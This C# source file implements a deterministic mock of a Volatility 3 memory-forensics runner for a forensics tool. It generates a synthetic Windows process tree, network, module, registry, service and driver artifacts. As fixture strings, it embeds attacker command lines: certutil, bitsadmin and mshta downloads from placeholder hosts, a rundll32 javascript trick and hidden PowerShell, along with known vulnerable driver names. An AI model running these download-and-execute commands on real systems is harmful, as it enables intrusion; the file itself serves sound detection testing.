using System.Text.Json;
using ForensIQ.Core.Abstractions;
using ForensIQ.Core.Enums;
using ForensIQ.Core.Integrations;

namespace ForensIQ.Infrastructure.Integrations;

/// <summary>
/// Deterministic mock. It derives synthetic indicators from run metadata and never reads or executes
/// the dump bytes. The honest limitation is part of the UI/API copy, not hidden in the implementation.
/// </summary>
public sealed class MockVolatilityRunner : IVolatilityRunner
{
    public const string ToolName = "Volatility 3 (mock)";
    public const string ToolVersion = "3.0.0-mock";

    private static readonly JsonSerializerOptions JsonOptions = new()
    {
        PropertyNamingPolicy = JsonNamingPolicy.CamelCase,
        WriteIndented = false,
    };

    private static readonly string[] DefaultPlugins =
    [
        "windows.pslist.PsList",
        "windows.netscan.NetScan",
        "windows.modules.Modules",
        "windows.registry.UserAssist",
        "windows.svcscan.SvcScan",
        "windows.driverscan.DriverScan",
    ];

    private static readonly string[] NoIndicators = [];
    private static readonly string[] EncodedCommand = ["encoded-command"];
    private static readonly string[] HiddenProcess = ["hidden-process"];
    private static readonly string[] UnsignedModule = ["unsigned-module"];
    private static readonly string[] UnusualPort = ["unusual-listening-port"];
    private static readonly string[] RegistryAutostart = ["registry-autostart"];
    private static readonly string[] SuspiciousService = ["known-suspicious-service"];
    private static readonly string[] UnexpectedDriver = ["unexpected-driver"];
    private static readonly string[] OtherReviewed = ["other-reviewed"];
    private static readonly string[] SvchostGroups = ["netsvcs", "localService", "appmodel"];
    private static readonly string[] SvchostServices = ["Dnscache", "RpcSs", "Schedule"];
    private static readonly int[] C2Ports = [4444, 8080, 443, 8443];
    private static readonly string[] C2Addresses = ["203.0.113.9", "198.51.100.23", "192.0.2.66"];
    private static readonly int[] Stage2Ports = [8080, 443];

    public Task<VolatilityRunResult> RunAsync(
        VolatilityRunRequest request,
        CancellationToken cancellationToken = default)
    {
        ArgumentNullException.ThrowIfNull(request);
        cancellationToken.ThrowIfCancellationRequested();

        var artifacts = BuildArtifacts(request);
        var plugins = new List<VolatilityPluginOutput>(DefaultPlugins.Length);
        var pluginNames = request.PluginNames.Count == 0 ? DefaultPlugins : request.PluginNames.ToArray();

        foreach (var pluginName in pluginNames)
        {
            var owned = artifacts
                .Where(artifact => artifact.StableId.StartsWith(PrefixFor(pluginName), StringComparison.Ordinal))
                .ToArray();

            plugins.Add(new VolatilityPluginOutput(
                PluginName: pluginName,
                PluginVersion: "mock-1.0",
                Status: PluginRunStatus.Completed,
                ExitCode: 0,
                DurationMs: 1,
                RowCount: owned.Length,
                OutputPath: null,
                ErrorMessage: null,
                Artifacts: owned));
        }

        var rawJson = JsonSerializer.Serialize(
            new
            {
                schemaVersion = "forensiq.volatility.mock.v1",
                analysisRunId = request.AnalysisRunId,
                evidenceId = request.EvidenceId,
                correlationId = request.CorrelationId,
                plugins,
            },
            JsonOptions);

        return Task.FromResult(new VolatilityRunResult(ToolName, ToolVersion, plugins, rawJson));
    }

    private static string PrefixFor(string pluginName) => pluginName switch
    {
        var name when name.Contains("pslist", StringComparison.OrdinalIgnoreCase) => "proc-",
        var name when name.Contains("netscan", StringComparison.OrdinalIgnoreCase) => "net-",
        var name when name.Contains("modules", StringComparison.OrdinalIgnoreCase) => "mod-",
        var name when name.Contains("registry", StringComparison.OrdinalIgnoreCase) => "reg-",
        var name when name.Contains("svcscan", StringComparison.OrdinalIgnoreCase) => "svc-",
        var name when name.Contains("driverscan", StringComparison.OrdinalIgnoreCase) => "drv-",
        _ => "unknown-",
    };

    /// <summary>
    /// Builds a deterministic, evidence-seeded artifact set: a plausible Windows process tree
    /// plus network, module, registry, service and driver artifacts. The seed derives only from
    /// run metadata (never dump bytes), so the same evidence always yields the same tree while
    /// different evidence produces visibly different scenarios.
    /// </summary>
    private static List<NormalizedArtifactData> BuildArtifacts(VolatilityRunRequest request)
    {
        var seed = Math.Abs(request.EvidenceId % 997) * 31 + 7;
        var rng = new Random(seed);
        var boot = new DateTime(2026, 1, 1, 0, 0, 0, DateTimeKind.Utc).AddMinutes(seed % 720);
        var artifacts = new List<NormalizedArtifactData>(40);

        void Process(string id, string name, int pid, int ppid, string commandLine, string imagePath,
            string user, DateTime at, bool suspicious = false, IReadOnlyList<string>? indicators = null)
        {
            artifacts.Add(Artifact(
                id, NormalizedArtifactType.Process, name, at,
                $$"""{"pid":{{pid}},"parentPid":{{ppid}},"commandLine":{{JsonSerializer.Serialize(commandLine)}},"imagePath":{{JsonSerializer.Serialize(imagePath)}},"user":{{JsonSerializer.Serialize(user)}}}""",
                suspicious, indicators ?? NoIndicators));
        }

        // --- Base Windows process tree -------------------------------------
        Process("proc-system", "System", 4, 0, "", "", "NT AUTHORITY\\SYSTEM", boot);
        Process("proc-smss", "smss.exe", 500, 4, @"\SystemRoot\System32\smss.exe", @"C:\Windows\System32\smss.exe",
            "NT AUTHORITY\\SYSTEM", boot.AddSeconds(2));
        Process("proc-csrss", "csrss.exe", 640, 500, @"\SystemRoot\System32\csrss.exe", @"C:\Windows\System32\csrss.exe",
            "NT AUTHORITY\\SYSTEM", boot.AddSeconds(4));
        Process("proc-wininit", "wininit.exe", 704, 500, @"\SystemRoot\System32\wininit.exe", @"C:\Windows\System32\wininit.exe",
            "NT AUTHORITY\\SYSTEM", boot.AddSeconds(5));
        Process("proc-services", "services.exe", 812, 704, @"\SystemRoot\System32\services.exe", @"C:\Windows\System32\services.exe",
            "NT AUTHORITY\\SYSTEM", boot.AddSeconds(7));
        Process("proc-lsass", "lsass.exe", 844, 704, @"\SystemRoot\System32\lsass.exe", @"C:\Windows\System32\lsass.exe",
            "NT AUTHORITY\\SYSTEM", boot.AddSeconds(8));
        Process("proc-winlogon", "winlogon.exe", 900, 704, @"\SystemRoot\System32\winlogon.exe", @"C:\Windows\System32\winlogon.exe",
            "NT AUTHORITY\\SYSTEM", boot.AddSeconds(9));

        var svchostCount = 2 + rng.Next(0, 2);
        for (var i = 0; i < svchostCount; i++)
        {
            var pid = 980 + i * 64;
            Process($"proc-svchost-{i + 1}", "svchost.exe", pid, 812,
                $"-k {SvchostGroups[rng.Next(SvchostGroups.Length)]} -s {SvchostServices[rng.Next(SvchostServices.Length)]}",
                @"C:\Windows\System32\svchost.exe", i == 0 ? "NT AUTHORITY\\SYSTEM" : "NT AUTHORITY\\LOCAL SERVICE",
                boot.AddSeconds(11 + i * 2));
        }

        Process("proc-userinit", "userinit.exe", 1500, 900, @"C:\Windows\System32\userinit.exe", @"C:\Windows\System32\userinit.exe",
            "CORP\\analyst", boot.AddMinutes(14));
        Process("proc-explorer", "explorer.exe", 2200, 1500, @"C:\Windows\explorer.exe", @"C:\Windows\explorer.exe",
            "CORP\\analyst", boot.AddMinutes(14).AddSeconds(3));

        // Benign user applications — the set varies per evidence seed.
        var benignApps = new[]
        {
            ("proc-notepad", "notepad.exe", 4416, @"C:\Windows\System32\notepad.exe"),
            ("proc-chrome", "chrome.exe", 4520, @"C:\Program Files\Google\Chrome\Application\chrome.exe"),
            ("proc-outlook", "outlook.exe", 4630, @"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"),
            ("proc-teams", "Teams.exe", 4740, @"C:\Users\analyst\AppData\Local\Microsoft\Teams\current\Teams.exe"),
        };
        foreach (var (id, name, pid, path) in benignApps.Take(rng.Next(1, benignApps.Length + 1)))
        {
            Process(id, name, pid, 2200, $"\"{path}\"", path, "CORP\\analyst",
                boot.AddMinutes(60 + rng.Next(0, 240)));
        }

        // --- Suspicious execution chain (varies per evidence) --------------
        var attackAt = boot.AddMinutes(14 + rng.Next(0, 30));
        var payloads = new[]
        {
            ("powershell.exe", @"powershell.exe -enc SQBFAFgA", EncodedCommand),
            ("mshta.exe", "mshta.exe https://cdn-update.example/payload.hta", EncodedCommand),
            ("certutil.exe", "certutil.exe -urlcache -split -f http://198.51.100.23/p.exe C:\\Windows\\Temp\\p.exe", OtherReviewed),
            ("rundll32.exe", "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"", EncodedCommand),
            ("wscript.exe", "wscript.exe C:\\Users\\Public\\upd.vbs", OtherReviewed),
        };
        var payload = payloads[rng.Next(payloads.Length)];
        var dropper = rng.Next(2) == 0 ? "cmd.exe" : "powershell.exe";
        var dropPid = 6100;
        Process("proc-dropper", dropper, dropPid, 2200,
            dropper == "cmd.exe" ? @"cmd.exe /c whoami" : "powershell.exe -nop -w hidden",
            $@"C:\Windows\System32\{dropper}", "CORP\\analyst", attackAt.AddSeconds(-20));
        Process("proc-payload", payload.Item1, 6200, dropPid, payload.Item2,
            $@"C:\Windows\System32\{payload.Item1}", "CORP\\analyst", attackAt,
            suspicious: true, indicators: payload.Item3);

        // Occasional second-stage LOLBin.
        if (rng.Next(3) == 0)
        {
            Process("proc-stage2", "bitsadmin.exe", 6300, 6200,
                "bitsadmin.exe /transfer job /download /priority foreground http://203.0.113.9/j.bin C:\\Users\\Public\\j.bin",
                @"C:\Windows\System32\bitsadmin.exe", "CORP\\analyst", attackAt.AddMinutes(1),
                suspicious: true, indicators: OtherReviewed);
        }

        // Hidden process artifact — a process with no discoverable parent chain.
        if (rng.Next(2) == 0)
        {
            Process("proc-hidden", "svcmgr.exe", 6400, 0, "", @"C:\\Windows\\System32\\svcmgr.exe",
                "NT AUTHORITY\\SYSTEM", attackAt.AddMinutes(2),
                suspicious: true, indicators: HiddenProcess);
        }

        // --- Network connections ---------------------------------------------
        void Connection(string id, string processName, int pid, string localAddress, int localPort,
            string remoteAddress, int remotePort, string protocol, DateTime at,
            bool suspicious = false, IReadOnlyList<string>? indicators = null)
        {
            artifacts.Add(Artifact(
                id, NormalizedArtifactType.NetworkConnection, processName, at,
                $$"""{"localAddress":{{JsonSerializer.Serialize(localAddress)}},"localPort":{{localPort}},"remoteAddress":{{JsonSerializer.Serialize(remoteAddress)}},"remotePort":{{remotePort}},"protocol":{{JsonSerializer.Serialize(protocol)}},"processName":{{JsonSerializer.Serialize(processName)}},"pid":{{pid}}}""",
                suspicious, indicators ?? NoIndicators));
        }

        Connection("net-svchost-dns", "svchost.exe", 980, "10.0.0.12", 53, "10.0.0.2", 53, "UDP", boot.AddMinutes(3));
        Connection("net-explorer-update", "explorer.exe", 2200, "10.0.0.12", 51200, "0.0.0.0", 0, "TCP", boot.AddMinutes(30));

        var c2Port = C2Ports[rng.Next(C2Ports.Length)];
        Connection("net-payload-c2", payload.Item1, 6200, "10.0.0.12", 51234,
            C2Addresses[rng.Next(C2Addresses.Length)], c2Port,
            "TCP", attackAt.AddSeconds(45), suspicious: true, indicators: UnusualPort);

        if (rng.Next(2) == 0)
        {
            Connection("net-stage2-c2", "bitsadmin.exe", 6300, "10.0.0.12", 51240,
                "203.0.113.77", Stage2Ports[rng.Next(Stage2Ports.Length)], "TCP", attackAt.AddMinutes(2),
                suspicious: true, indicators: UnusualPort);
        }

        // --- Modules ----------------------------------------------------------
        void Module(string id, string name, int pid, string path, bool signed, DateTime at,
            bool suspicious = false, IReadOnlyList<string>? indicators = null)
        {
            artifacts.Add(Artifact(
                id, NormalizedArtifactType.Module, name, at,
                $$"""{"pid":{{pid}},"path":{{JsonSerializer.Serialize(path)}},"signed":{{(signed ? "true" : "false")}},"company":"Microsoft Corporation"}""",
                suspicious, indicators ?? NoIndicators));
        }

        Module("mod-ntdll", "ntdll.dll", 6200, @"C:\Windows\System32\ntdll.dll", true, attackAt);
        Module("mod-kernel32", "kernel32.dll", 6200, @"C:\Windows\System32\kernel32.dll", true, attackAt);
        var unsignedNames = new[] { "upd.dll", "helper64.dll", "cache.dat.dll", "winupd.dll" };
        var unsignedName = unsignedNames[rng.Next(unsignedNames.Length)];
        Module("mod-unsigned", unsignedName, 6200,
            $"C:\\Users\\Public\\{unsignedName}", false, attackAt.AddMinutes(1),
            suspicious: true, indicators: UnsignedModule);
        Module("mod-explorer-shell32", "shell32.dll", 2200, @"C:\Windows\System32\shell32.dll", true, boot.AddMinutes(15));

        // --- Registry -----------------------------------------------------------
        artifacts.Add(Artifact(
            "reg-run-key", NormalizedArtifactType.Registry, @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
            attackAt.AddMinutes(3),
            $$"""{"key":"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run","value":"WindowsUpdate","data":"C:\\Users\\Public\\upd.exe"}""",
            true, RegistryAutostart));
        artifacts.Add(Artifact(
            "reg-mru", NormalizedArtifactType.Registry, @"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU",
            boot.AddMinutes(70),
            """{"key":"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU","value":"a","data":"notepad.exe"}""",
            false, NoIndicators));

        // --- Services --------------------------------------------------------------
        artifacts.Add(Artifact(
            "svc-suspicious", NormalizedArtifactType.Service, "UpdateAssistSvc",
            attackAt.AddMinutes(4),
            """{"name":"UpdateAssistSvc","displayName":"Update Assist Service","path":"C:\\Users\\Public\\upd.exe","startType":"Auto","state":"Running"}""",
            true, SuspiciousService));
        artifacts.Add(Artifact(
            "svc-dnscache", NormalizedArtifactType.Service, "Dnscache",
            boot.AddSeconds(12),
            """{"name":"Dnscache","displayName":"DNS Client","path":"C:\\Windows\\System32\\svchost.exe -k NetworkService","startType":"Auto","state":"Running"}""",
            false, NoIndicators));

        // --- Drivers -----------------------------------------------------------------
        var driverNames = new[] { "gdrv.sys", "ene.sys", "rtcore64.sys", "dbutil_2_3.sys" };
        var driverName = driverNames[rng.Next(driverNames.Length)];
        artifacts.Add(Artifact(
            "drv-unsigned", NormalizedArtifactType.Driver, driverName, attackAt.AddMinutes(5),
            $$"""{"name":{{JsonSerializer.Serialize(driverName)}},"path":"C:\\Windows\\System32\\drivers\\{{driverName}}","signature":"Unsigned","company":""}""",
            true, UnexpectedDriver));

        return artifacts;
    }

    private static NormalizedArtifactData Artifact(
        string stableId,
        NormalizedArtifactType type,
        string name,
        DateTime? occurredAtUtc,
        string dataJson,
        bool isSuspicious,
        IReadOnlyList<string> indicators)
    {
        using var document = JsonDocument.Parse(dataJson);
        var canonical = JsonSerializer.Serialize(document.RootElement, JsonOptions);
        return new NormalizedArtifactData(
            stableId, type, name, occurredAtUtc, canonical, isSuspicious, indicators);
    }
}
